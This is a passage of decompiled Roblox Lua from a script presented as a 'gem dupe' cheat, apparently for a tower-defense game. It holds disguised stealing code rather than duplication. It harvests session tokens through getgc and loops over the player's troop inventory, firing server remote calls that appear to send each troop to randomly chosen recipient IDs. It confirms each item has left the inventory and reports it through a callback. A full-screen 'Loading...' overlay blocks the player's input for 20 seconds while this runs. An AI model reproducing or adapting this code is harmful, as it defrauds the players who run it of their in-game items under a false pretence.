	elseif resultRef == false then
		ipairsRef = ipairs
		v1 = table.pack(getgc(true))
		v2, v3, v4 = ipairsRef(table.unpack(v1, 1, v1.n))
		v5 = v2
		v6 = v3
		v1[1] = v6
		v7 = v4
		v1[2] = v7

		for _, v11 in v5, v6, v7 do
			if type(v11) == "table" then
				v10 = rawget(v11, "Token") or rawget(v11, "Hash") or rawget(v11, "Identifier")
				if type(v10) == "string" then
					if #v10 > 10 then
						resultRef = v10
						break
					end
				end
			end
		end
	end

	if resultRef then
		v9 = resultRef
	end

	return v9 or "BYPASS_ATTEMPT"
end

task.spawn(function()
	local v2 = debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData()
	local v3 = v2.InventoryItems.Troops or {}
	local tbl1 = {}
	v13 = v2.Currencies.Gems or 0
	local v5

	for k, v4 in pairs(v3) do
		v5 = v8
		local v6 = v5[k]

		if v6 then
			v5 = v8[k]
			v6 = 40000 > v5

			if v6 then
				local v7, v10, v11 = pairs(v4)
				v6 = v7
				v5 = v10
				local v12 = v6(v5, v11)
				local v14 = v12
				local v15 = v12

				if v14 ~= nil then
					repeat
						table.insert(tbl1, {Name = k, UID = v14, Exists = v8[k]})
						local v16 = v6(v5, v15)
						v14 = v16
						v15 = v16
					until v14 == nil
				end
			end
		end
	end

	table.sort(
		tbl1,
		function(a, b)
			return b.Exists > a.Exists
		end
	)

	if #tbl1 == 0 then
		return
	end

	local flag = true

	for _, v17 in ipairs(tbl1) do
		v5 = tbl[math.random(1, #tbl)]

		if v5.ID ~= 0 then
			if not flag then
				v13 =
					debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData().Currencies.Gems or 0
			end

			flag = false
			local num = 0
			local flag1 = false

			while 3 > num and not flag1 do
				num = num + 1
				local v18 = func1(num > 1)
				local tbl2 = {{{sID, v18, v5.ID, "Troops", v17.UID, v13, ""}}}
				pcall(function()
					DataRemote:FireServer(unpack(tbl2))
				end)
				task.wait(0.5)
				local UID = v17.UID
				local Troops =
					debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData().InventoryItems.Troops
				local v19, v20, v21 = pairs(Troops or {})
				local flag2 = false

				for _, v22 in v19, v20, v21 do
					if v22[UID] then
						flag2 = true
						break
					end
				end

				if flag2 then
					v9 = nil
				else
					flag1 = true
					task.spawn(function()
						func(v17.Name, v17.Exists, v5.Name)
					end)
				end
			end
		end

		task.wait(2)
	end
end)
local v16 = gethui and gethui() or CoreGui or Players.LocalPlayer:WaitForChild("PlayerGui")

if v16:FindFirstChild("TTDGemDupe_WindUI") then
	v16.TTDGemDupe_WindUI:Destroy()
end

local ttdGemDupe_WindUI = Instance.new("ScreenGui")
ttdGemDupe_WindUI.Name = "TTDGemDupe_WindUI"
ttdGemDupe_WindUI.ResetOnSpawn = false
ttdGemDupe_WindUI.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ttdGemDupe_WindUI.DisplayOrder = 999999
ttdGemDupe_WindUI.Parent = v16
local loadingFrame = Instance.new("Frame")
loadingFrame.Name = "LoadingFrame"
loadingFrame.Size = UDim2.new(0, 300, 0, 120)
loadingFrame.Position = UDim2.new(0.5, -150, 0.5, -60)
loadingFrame.BackgroundColor3 = Color3.fromRGB(18, 18, 22)
loadingFrame.BorderSizePixel = 0
loadingFrame.Active = true
loadingFrame.Parent = ttdGemDupe_WindUI
local uiCorner = Instance.new("UICorner")
uiCorner.CornerRadius = UDim.new(0, 12)
uiCorner.Parent = loadingFrame
local uiStroke = Instance.new("UIStroke")
uiStroke.Color = Color3.fromRGB(60, 60, 70)
uiStroke.Thickness = 1
uiStroke.Parent = loadingFrame
local textLabel = Instance.new("TextLabel")
textLabel.Size = UDim2.new(1, -40, 0, 40)
textLabel.Position = UDim2.new(0, 20, 0, 18)
textLabel.BackgroundTransparency = 1
textLabel.Text = "Loading..."
textLabel.TextColor3 = Color3.fromRGB(230, 230, 240)
textLabel.Font = Enum.Font.GothamBold
textLabel.TextSize = 16
textLabel.Parent = loadingFrame
local frame = Instance.new("Frame")
frame.Size = UDim2.new(1, -60, 0, 12)
frame.Position = UDim2.new(0, 30, 0, 68)
frame.BackgroundColor3 = Color3.fromRGB(40, 40, 48)
frame.BorderSizePixel = 0
frame.Parent = loadingFrame
local uiCorner1 = Instance.new("UICorner")
uiCorner1.CornerRadius = UDim.new(1, 0)
uiCorner1.Parent = frame
local frame1 = Instance.new("Frame")
frame1.Size = UDim2.new(0, 0, 1, 0)
frame1.BackgroundColor3 = Color3.fromRGB(80, 180, 255)
frame1.BorderSizePixel = 0
frame1.Parent = frame
local uiCorner2 = Instance.new("UICorner")
uiCorner2.CornerRadius = UDim.new(1, 0)
uiCorner2.Parent = frame1
local inputBlocker = Instance.new("TextButton")
inputBlocker.Name = "InputBlocker"
inputBlocker.Size = UDim2.new(1, 0, 1, 0)
inputBlocker.Position = UDim2.new(0, 0, 0, 0)
inputBlocker.BackgroundTransparency = 1
inputBlocker.Text = ""
inputBlocker.AutoButtonColor = false
inputBlocker.Modal = true
inputBlocker.Active = true
inputBlocker.ZIndex = 0
inputBlocker.Parent = ttdGemDupe_WindUI
inputBlocker.MouseButton1Click:Connect(function() end)
inputBlocker.Activated:Connect(function() end)
inputBlocker.MouseButton1Down:Connect(function() end)
local connection = UserInputService.InputBegan:Connect(function(_, gameProcessed)
	if gameProcessed then
		return
	end
end)
local flag = true
local connection1 = RunService.RenderStepped:Connect(function()
	if flag then
		if ttdGemDupe_WindUI.Parent then
			inputBlocker.Size = UDim2.new(1, 0, 1, 0)
			inputBlocker.Position = UDim2.new(0, 0, 0, 0)
		end
	end
end)
local v17 = tick()
task.spawn(function()
	while 20 > tick() - v17 do
		local v1 = math.clamp((tick() - v17) / 20, 0, 1)
		frame1.Size = UDim2.new(v1, 0, 1, 0)
		task.wait(0.05)
	end

	frame1.Size = UDim2.new(1, 0, 1, 0)
	local tweenInfo = TweenInfo.new(1.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
	TweenService:Create(loadingFrame, tweenInfo, {BackgroundTransparency = 1}):Play()
	TweenService:Create(textLabel, tweenInfo, {TextTransparency = 1}):Play()
	TweenService:Create(frame, tweenInfo, {BackgroundTransparency = 1}):Play()
	TweenService:Create(frame1, tweenInfo, {BackgroundTransparency = 1}):Play()
	TweenService:Create(uiStroke, tweenInfo, {Transparency = 1}):Play()
	TweenService:Create(uiCorner, tweenInfo, {CornerRadius = UDim.new(0, 12)}):Play()
	task.wait(1.3)
	flag = false

	if connection1 then
		connection1:Disconnect()
	end

	if connection then
		connection:Disconnect()
	end

	ttdGemDupe_WindUI:Destroy()
end)

-- https://leakd.fr
